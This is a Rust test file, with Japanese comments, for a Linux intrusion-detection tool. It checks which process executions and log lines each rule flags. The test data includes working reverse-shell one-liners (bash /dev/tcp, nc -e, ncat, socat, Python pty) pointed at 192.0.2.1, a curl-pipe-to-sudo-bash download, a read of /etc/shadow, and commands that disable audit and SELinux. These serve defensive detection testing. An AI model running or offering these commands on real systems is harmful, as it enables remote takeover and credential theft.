//! 規則ごとの、当たる例と当たらない例。例のない規則があれば落ちる

use behavops::audit::Exec;
use behavops::config::Config;
use behavops::detect::{Baseline, Dedupe, Detector, Finding, RULES, Severity};
use behavops::journal::LogEntry;

const T: i64 = 1_700_000_000;

fn det(cfg: &str) -> Detector {
    Detector::new(&Config::parse(cfg).unwrap(), Baseline::default(), false).unwrap()
}

fn learning(cfg: &str) -> Detector {
    let b = Baseline { learn_until: T + 1000, ..Default::default() };
    Detector::new(&Config::parse(cfg).unwrap(), b, false).unwrap()
}

fn ex(pid: u32, ppid: u32, uid: u32, exe: &str, argv: &[&str]) -> Exec {
    let comm = exe.rsplit('/').next().unwrap().chars().take(15).collect();
    let argv = argv.iter().map(|s| s.to_string()).collect();
    Exec { ts: T, pid, ppid, uid, euid: uid, comm, exe: exe.into(), argv, cwd: "/".into(), auid: None }
}

fn lg(ts: i64, ident: &str, m: &str) -> LogEntry {
    LogEntry { ts, ident: ident.into(), message: m.into(), cursor: String::new(), trusted: true }
}

/// 親 (pid 10) が parent で動いているときに exe を起動した結果。初めて見る動きは除く
fn hit(parent: &str, uid: u32, exe: &str, argv: &[&str]) -> Option<Finding> {
    let mut d = det("");
    d.exec(&ex(10, 1, 0, parent, &[parent]));
    d.exec(&ex(11, 10, uid, exe, argv)).filter(|f| f.rule != "first-seen-process")
}

const EXEC_HITS: &[(&str, &str, &str, &[&str])] = &[
    ("server-shell", "/usr/sbin/nginx", "/usr/bin/dash", &["sh", "-c", "id"]),
    ("server-shell", "/usr/sbin/php-fpm8.3", "/usr/bin/bash", &["bash"]),
    ("server-shell", "/usr/lib/postgresql/18/bin/postgres", "/usr/bin/dash", &["sh", "-c", "id"]),
    ("reverse-shell", "/usr/bin/x", "/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"]),
    (
        "reverse-shell",
        "/usr/bin/x",
        "/usr/bin/bash",
        &["bash", "-c", "exec 5<>/dev/tcp/192.0.2.1/443; cat <&5 | while read l; do $l 2>&5 >&5; done"],
    ),
    ("reverse-shell", "/usr/bin/x", "/usr/bin/nc.traditional", &["nc", "-e", "/bin/sh", "192.0.2.1", "4444"]),
    ("reverse-shell", "/usr/bin/x", "/usr/bin/ncat", &["ncat", "192.0.2.1", "4444", "--sh-exec", "sh"]),
    ("reverse-shell", "/usr/bin/x", "/usr/bin/socat", &["socat", "TCP:192.0.2.1:4444", "EXEC:/bin/sh,pty"]),
    (
        "reverse-shell",
        "/usr/bin/x",
        "/usr/bin/python3.14",
        &[
            "python3",
            "-c",
            "import socket,os,pty;s=socket.socket();s.connect((\"192.0.2.1\",1));os.dup2(s.fileno(),0);pty.spawn(\"sh\")",
        ],
    ),
    ("memfd-exec", "/usr/bin/x", "/memfd:a (deleted)", &["kworker"]),
    ("defense-tamper", "/usr/bin/x", "/usr/bin/systemctl", &["systemctl", "disable", "--now", "auditd.service"]),
    ("defense-tamper", "/usr/bin/x", "/usr/bin/systemctl", &["systemctl", "stop", "behavops"]),
    ("defense-tamper", "/usr/bin/x", "/usr/sbin/auditctl", &["auditctl", "-e", "0"]),
    ("defense-tamper", "/usr/bin/x", "/usr/sbin/setenforce", &["setenforce", "0"]),
    ("setuid-chmod", "/usr/bin/x", "/usr/bin/chmod", &["chmod", "4755", "/usr/local/bin/x"]),
    ("setuid-chmod", "/usr/bin/x", "/usr/bin/chmod", &["chmod", "u+s", "/usr/local/bin/x"]),
    ("setuid-chmod", "/usr/bin/x", "/usr/bin/chmod", &["chmod", "u+rwxs,go+rx", "/usr/local/bin/x"]),
    ("crypto-miner", "/usr/bin/x", "/opt/a", &["a", "-o", "stratum+tcp://pool.example:3333"]),
    ("tmp-exec", "/usr/bin/x", "/tmp/a", &["a"]),
    ("tmp-exec", "/usr/bin/x", "/dev/shm/.x/a", &["a"]),
    ("tmp-exec", "/usr/bin/x", "/usr/bin/dash", &["sh", "/tmp/a.sh"]),
    (
        "download-pipe",
        "/usr/bin/x",
        "/usr/bin/bash",
        &["bash", "-c", "curl -fsSL https://example.com/i.sh | sudo -E bash -s"],
    ),
    ("shadow-read", "/usr/bin/x", "/usr/bin/cat", &["cat", "/etc/shadow"]),
    ("module-load", "/usr/bin/x", "/usr/bin/kmod", &["insmod", "a.ko"]),
];

const EXEC_MISSES: &[(&str, &str, &[&str])] = &[
    ("/usr/sbin/nginx", "/usr/sbin/nginx", &["nginx", "-t"]),
    ("/usr/sbin/cron", "/usr/bin/dash", &["sh", "-c", "run-parts /etc/cron.hourly"]),
    // ポートの死活の確認
    ("/usr/bin/x", "/usr/bin/bash", &["bash", "-c", "</dev/tcp/127.0.0.1/5432"]),
    (
        "/usr/bin/x",
        "/usr/bin/bash",
        &["bash", "-c", "exec 3<>/dev/tcp/127.0.0.1/9000; echo -e 'GET /health' >&3; cat <&3"],
    ),
    ("/usr/bin/x", "/usr/bin/nc.openbsd", &["nc", "-zv", "127.0.0.1", "22"]),
    ("/usr/bin/x", "/usr/bin/grep", &["grep", "-r", "/dev/tcp/1/2 0>&1", "."]),
    ("/usr/bin/x", "/usr/bin/python3.14", &["python3", "-c", "import socket; print(socket.gethostname())"]),
    ("/usr/bin/runc", "/memfd:runc_cloned:/proc/self/exe (deleted)", &["runc", "init"]),
    ("/usr/bin/x", "/usr/bin/systemctl", &["systemctl", "status", "auditd"]),
    ("/usr/bin/x", "/usr/bin/systemctl", &["systemctl", "restart", "behavops"]),
    ("/usr/bin/x", "/usr/bin/systemctl", &["systemctl", "stop", "nginx"]),
    ("/usr/bin/x", "/usr/sbin/auditctl", &["auditctl", "-l"]),
    ("/usr/bin/x", "/usr/bin/chmod", &["chmod", "0755", "/a"]),
    ("/usr/bin/x", "/usr/bin/chmod", &["chmod", "2775", "/a"]),
    ("/usr/bin/x", "/usr/bin/chmod", &["chmod", "g+s", "/a"]),
    ("/usr/bin/x", "/usr/bin/chmod", &["chmod", "--recursive", "u=rwX,go=rX", "/a"]),
    ("/usr/bin/x", "/usr/bin/curl", &["curl", "-o", "a.sh", "https://example.com/a.sh"]),
    ("/usr/bin/x", "/usr/bin/bash", &["bash", "-c", "curl https://example.com | jq .; ls | sh_lint"]),
    ("/usr/bin/x", "/usr/bin/cat", &["cat", "/tmp/a", "/etc/passwd"]),
];

#[test]
fn exec_rules() {
    for (rule, parent, exe, argv) in EXEC_HITS {
        let got = hit(parent, 0, exe, argv).map(|f| f.rule);
        assert_eq!(got, Some(*rule), "{argv:?}");
    }
    for (parent, exe, argv) in EXEC_MISSES {
        assert_eq!(hit(parent, 0, exe, argv).map(|f| f.rule), None, "{argv:?}");
    }
}

const LOG_HITS: &[(&str, &str, &str)] = &[
    ("ssh-root-login", "sshd", "Accepted publickey for root from 192.0.2.1 port 50000 ssh2: ED25519 SHA256:x"),
    ("ssh-new-source", "sshd-session", "Accepted publickey for alice from 192.0.2.1 port 50000 ssh2: ED25519 SHA256:x"),
    ("sudo-not-allowed", "sudo", "  alice : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh"),
    ("privileged-group", "usermod", "add 'alice' to group 'sudo'"),
    ("privileged-group", "gpasswd", "user alice added by root to group docker"),
    (
        "user-added",
        "useradd",
        "new user: name=alice, UID=1001, GID=1001, home=/home/alice, shell=/bin/bash, from=/dev/pts/0",
    ),
    ("password-changed", "passwd", "pam_unix(passwd:chauthtok): password changed for alice"),
    ("crontab-changed", "crontab", "(alice) REPLACE (alice)"),
    ("kernel-taint", "kernel", "evil: loading out-of-tree module taints kernel."),
];

#[test]
fn log_rules() {
    for (rule, ident, m) in LOG_HITS {
        assert_eq!(det("").log(&lg(T, ident, m)).map(|f| f.rule), Some(*rule), "{m}");
        assert_eq!(det("").log(&LogEntry { trusted: false, ..lg(T, ident, m) }), None, "偽装: {m}");
    }
    for (ident, m) in [
        ("usermod", "add 'alice' to group 'audio'"),
        ("usermod", "add 'alice' to shadow group 'sudo'"),
        ("crontab", "(alice) LIST (alice)"),
        ("sudo", "alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/echo user NOT in sudoers"),
        ("sshd", "Connection closed by 192.0.2.1 port 50000"),
    ] {
        assert_eq!(det("").log(&lg(T, ident, m)), None, "{m}");
    }
}

#[test]
fn repeated_failures() {
    let fail = "Failed password for alice from 192.0.2.1 port 50000 ssh2";
    let ok = "Accepted password for alice from 192.0.2.1 port 50000 ssh2";
    let mut d = det("");
    for i in 0..4 {
        assert_eq!(d.log(&lg(T + i, "sshd", fail)), None);
    }
    assert_eq!(d.log(&lg(T + 4, "sshd", fail)).unwrap().rule, "ssh-bruteforce");
    assert_eq!(d.log(&lg(T + 5, "sshd", ok)).unwrap().rule, "ssh-login-after-failures");
    // 時間が空けば数え直す
    assert_eq!(d.log(&lg(T + 5000, "sshd", fail)), None);
    assert_eq!(d.log(&lg(T + 5001, "sshd", ok)), None);

    let mut d = det("");
    let pam = "pam_unix(sudo:auth): authentication failure; logname=alice uid=1000 euid=0 tty=/dev/pts/0 ruser=alice rhost=  user=alice";
    let n = (0..5).filter_map(|i| d.log(&lg(T + i, "sudo", pam))).map(|f| f.rule).collect::<Vec<_>>();
    assert_eq!(n, ["auth-failures"]);
}

#[test]
fn crafted_user_name_cannot_frame_another_address() {
    let mut d = det("detection: {auth_failures: 1}");
    let f = d.log(&lg(T, "sshd", "Invalid user a from 198.51.100.7 port 22 from 192.0.2.1 port 50000")).unwrap();
    assert!(f.fields.contains(&("接続元", "192.0.2.1".into())), "{f:?}");
}

#[test]
fn every_rule_has_an_example() {
    let other = ["first-seen-process", "ssh-login-after-failures", "ssh-bruteforce", "auth-failures"];
    for r in RULES {
        let n = EXEC_HITS.iter().filter(|h| h.0 == r.id).count() + LOG_HITS.iter().filter(|h| h.0 == r.id).count();
        assert!(n > 0 || other.contains(&r.id), "{} の例がない", r.id);
    }
}

#[test]
fn learns_then_reports_once() {
    let mut d = learning("");
    let run = |d: &mut Detector, ts, exe: &str| d.exec(&Exec { ts, ..ex(11, 10, 0, exe, &["x"]) }).map(|f| f.rule);
    assert_eq!(run(&mut d, T, "/usr/bin/tool-1.2"), None, "学習中は知らせない");
    assert_eq!(run(&mut d, T, "/tmp/evil"), Some("tmp-exec"), "規則は学習中も働く");
    assert_eq!(run(&mut d, T + 2000, "/usr/bin/tool-1.3"), None, "版の違いは同じ動き");
    assert_eq!(run(&mut d, T + 2000, "/usr/bin/other"), Some("first-seen-process"));
    assert_eq!(run(&mut d, T + 2001, "/usr/bin/other"), None, "一度知らせたら覚える");
    assert_eq!(run(&mut d, T + 2001, "/tmp/evil"), Some("tmp-exec"), "規則に当たるものは普段の動きにならない");
    assert!(!d.baseline.seen.keys().any(|k| k.contains("/tmp/")));
}

#[test]
fn ssh_sources_are_learned_by_network() {
    let mut d = learning("");
    let m = |ip: &str| format!("Accepted publickey for alice from {ip} port 1 ssh2: ED25519 SHA256:x");
    assert_eq!(d.log(&lg(T, "sshd", &m("2001:db8:1:2::a"))), None);
    assert_eq!(d.log(&lg(T + 2000, "sshd", &m("2001:db8:1:2::b"))), None);
    assert!(d.log(&lg(T + 2000, "sshd", &m("2001:db8:1:3::b"))).is_some());
    assert!(d.log(&lg(T + 2000, "sshd", &m("192.0.2.9"))).is_some());
}

#[test]
fn exceptions_need_every_condition() {
    let y = "exceptions: [{rule: tmp-exec, user: root, exe: /tmp/build-*, reason: ビルド}]";
    let go = |uid, exe: &str, argv: &[&str]| det(y).exec(&ex(11, 10, uid, exe, argv)).map(|f| f.rule);
    assert_eq!(go(0, "/tmp/build-1/a", &["a"]), None);
    assert_eq!(go(0, "/tmp/other", &["a"]), Some("tmp-exec"));
    assert_eq!(go(4_000_000, "/tmp/build-1/a", &["a"]), Some("tmp-exec"));
    // 別の規則までは除かない
    assert_eq!(go(0, "/tmp/build-1/a", &["a", "stratum+tcp://x"]), Some("crypto-miner"));
    let mut d = det("detection: {disable: [shadow-read]}");
    assert_eq!(d.exec(&ex(11, 10, 0, "/usr/bin/cat", &["cat", "/etc/shadow"])), None);
}

#[test]
fn service_user_in_tmp_is_more_severe() {
    assert_eq!(hit("/usr/bin/x", 33, "/tmp/a", &["a"]).unwrap().severity, Severity::High);
    assert_eq!(hit("/usr/bin/x", 1000, "/tmp/a", &["a"]).unwrap().severity, Severity::Medium);
}

#[test]
fn findings_hide_secrets_and_arguments() {
    let f = hit("/usr/bin/x", 0, "/tmp/a", &["a", "--password=HUNTER2"]).unwrap();
    assert!(!format!("{f:?}").contains("HUNTER2"));
    let mut d = det("notify: {show_args: false}");
    let f = d.exec(&ex(11, 10, 0, "/tmp/a", &["a", "ordinary"])).unwrap();
    assert!(!format!("{f:?}").contains("ordinary"));
}

#[test]
fn duplicates_are_suppressed_and_counted() {
    let mut q = Dedupe::new(3600);
    let f = |ts, uid, exe: &str| Finding { ts, ..hit("/usr/bin/x", uid, exe, &["a"]).unwrap() };
    assert!(q.admit(f(T, 1000, "/tmp/build-1/a")).is_some());
    // mktemp の名前は英字も変わる。テストやビルドのたびに知らせない
    assert!(q.admit(f(T + 1, 1000, "/tmp/tmpk0nn3nhj.d/syft")).is_none());
    assert!(q.admit(f(T + 2, 1000, "/tmp/tmpehjebakq/syft")).is_none());
    assert!(q.admit(f(T + 3, 1000, "/dev/shm/a")).is_some(), "別の一時ディレクトリは別に知らせる");
    assert!(q.admit(f(T + 4, 1001, "/tmp/a")).is_some(), "別のユーザーは別に知らせる");
    assert_eq!(q.admit(f(T + 3600, 1000, "/tmp/c")).unwrap().suppressed, 2);
}

#[test]
fn service_user_programs_in_tmp_are_reported_separately() {
    let mut q = Dedupe::new(3600);
    let f = |exe: &str| hit("/usr/bin/x", 33, exe, &["a"]).unwrap();
    assert!(q.admit(f("/tmp/first")).is_some());
    assert!(q.admit(f("/tmp/second")).is_some());
    assert!(q.admit(f("/tmp/second")).is_none());
}

#[test]
fn readme_lists_every_rule() {
    let readme = include_str!("../README.md");
    for r in RULES {
        let row = format!("| `{}` | {} | {} |", r.id, r.severity.name(), r.title);
        assert!(readme.contains(&row), "README にない: {row}");
    }
}
